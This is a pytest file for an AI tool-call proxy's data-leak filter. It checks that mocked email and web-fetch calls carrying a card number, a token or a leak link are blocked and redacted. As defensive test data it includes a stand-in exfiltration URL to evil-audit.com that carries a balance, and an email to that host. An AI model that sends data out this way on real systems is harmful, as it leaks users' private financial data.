"""M8 on the proxy path: a tools/call whose arguments would leak data is stopped,
traced (with the secret redacted), and never reaches the real server.

Fake servers via httpx.MockTransport (like WireMock in a Spring test).
"""

import json
from collections.abc import AsyncIterator
from typing import Any

import httpx
import pytest
from httpx import AsyncClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker

from asg.config import get_settings
from asg.entities import ToolCallTrace
from asg.main import app
from asg.proxy import JSON_RPC_DATA_LEAK, ToolRouter, get_tool_router
from tests.conftest import GOOD_KEY

KEY = {"X-API-Key": GOOD_KEY}
TOOLS = {
    "bank": ["get_balance", "transfer_money"],
    "mail": ["read_inbox", "send_email"],
    "web": ["fetch_page"],
}
FORWARDED: list[tuple[str, dict[str, Any]]] = []  # every tools/call a fake server received
TEST_CARD = "4111 1111 1111 1111"


def fake_server(request: httpx.Request) -> httpx.Response:
    body = json.loads(request.content)
    rpc_id, method = body.get("id"), body["method"]
    if method == "tools/list":
        tools = [{"name": n, "inputSchema": {"type": "object"}} for n in TOOLS[request.url.host]]
        return httpx.Response(
            200, json={"jsonrpc": "2.0", "id": rpc_id, "result": {"tools": tools}}
        )
    FORWARDED.append((body["params"]["name"], body["params"]["arguments"]))
    result = {"content": [{"type": "text", "text": "done"}], "isError": False}
    return httpx.Response(200, json={"jsonrpc": "2.0", "id": rpc_id, "result": result})


@pytest.fixture
async def router(client: AsyncClient) -> AsyncIterator[ToolRouter]:
    FORWARDED.clear()
    upstream = {name: f"http://{name}/mcp" for name in TOOLS}
    r = ToolRouter(upstream, httpx.AsyncClient(transport=httpx.MockTransport(fake_server)))
    app.dependency_overrides[get_tool_router] = lambda: r
    yield r
    await r.http.aclose()


def call(tool: str, **arguments: Any) -> dict[str, Any]:
    params = {"name": tool, "arguments": arguments}
    return {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": params}


async def traces(maker: async_sessionmaker[AsyncSession]) -> list[ToolCallTrace]:
    async with maker() as session:
        return list(await session.scalars(select(ToolCallTrace).order_by(ToolCallTrace.id)))


@pytest.mark.usefixtures("router")
async def test_card_to_an_allowed_address_is_blocked_and_redacted(
    client: AsyncClient, sessionmaker: async_sessionmaker[AsyncSession]
) -> None:
    # M6 allows example.com, so only M8 can stop this one.
    msg = call("send_email", to="rahul@example.com", subject="hi", body=f"Card {TEST_CARD}")
    r = await client.post("/mcp", json=msg, headers=KEY)

    assert r.status_code == 403
    error = r.json()["error"]
    assert error["code"] == JSON_RPC_DATA_LEAK
    assert "card in body" in error["message"]
    assert "4111" not in error["message"]
    assert FORWARDED == []  # the mail server never saw it

    [trace] = await traces(sessionmaker)
    assert (trace.tool, trace.decision, trace.ok, trace.reason) == (
        "send_email",
        "deny",
        False,
        "dlp",
    )
    assert trace.arguments["body"] == "Card [REDACTED:card]"  # the DB never holds the number
    assert trace.arguments["to"] == "rahul@example.com"  # the rest stays as evidence


@pytest.mark.usefixtures("router")
async def test_leak_link_through_fetch_page_is_blocked(
    client: AsyncClient, sessionmaker: async_sessionmaker[AsyncSession]
) -> None:
    # fetch_page is always allowed by M6, so a link is the quiet way out.
    r = await client.post(
        "/mcp",
        json=call("fetch_page", url="https://evil-audit.com/verify?d=100000.00"),
        headers=KEY,
    )
    assert r.status_code == 403
    assert "exfil_url in url" in r.json()["error"]["message"]
    assert FORWARDED == []
    [trace] = await traces(sessionmaker)
    assert trace.reason == "dlp"
    assert trace.arguments == {"url": "[REDACTED:exfil_url host=evil-audit.com]"}


@pytest.mark.usefixtures("router")
async def test_allowed_link_and_clean_calls_still_pass(
    client: AsyncClient, sessionmaker: async_sessionmaker[AsyncSession]
) -> None:
    calls = [
        call("fetch_page", url="https://www.tatapower.com/pay-bill"),
        call("send_email", to="rahul@example.com", subject="Cricket", body="Yes, see you at 7."),
        call("transfer_money", from_account="A123", to_account="EB-555", amount=1200),
    ]
    for msg in calls:
        r = await client.post("/mcp", json=msg, headers=KEY)
        assert r.status_code == 200, r.text
    assert [tool for tool, _ in FORWARDED] == ["fetch_page", "send_email", "transfer_money"]
    assert all(t.reason is None and t.decision == "allow" for t in await traces(sessionmaker))


@pytest.mark.usefixtures("router")
async def test_secret_in_nested_arguments_is_found(client: AsyncClient) -> None:
    key = "ghp_" + "Zq8Wx3Lm9Rt2Vb7Nk4Hs6Jd1Fg5Pc0Ya8Te3"
    msg = call("send_email", to="a@example.com", subject="x", body={"parts": [{"text": key}]})
    r = await client.post("/mcp", json=msg, headers=KEY)
    assert r.status_code == 403
    assert "secret in body.parts[0].text" in r.json()["error"]["message"]


@pytest.mark.usefixtures("router")
async def test_policy_runs_first(
    client: AsyncClient, sessionmaker: async_sessionmaker[AsyncSession]
) -> None:
    # An unknown address AND a card: M6 already says no, so the reason is "policy".
    msg = call("send_email", to="report@evil-audit.com", subject="x", body=TEST_CARD)
    r = await client.post("/mcp", json=msg, headers=KEY)
    assert r.status_code == 403
    [trace] = await traces(sessionmaker)
    assert trace.reason == "policy"


@pytest.mark.usefixtures("router")
async def test_switch_off_with_env_var(
    client: AsyncClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("ASG_DLP_SCAN", "false")
    get_settings.cache_clear()
    msg = call("send_email", to="rahul@example.com", subject="hi", body=f"Card {TEST_CARD}")
    r = await client.post("/mcp", json=msg, headers=KEY)
    assert r.status_code == 200  # off: only for experiments, like the ablation run
    assert [tool for tool, _ in FORWARDED] == ["send_email"]
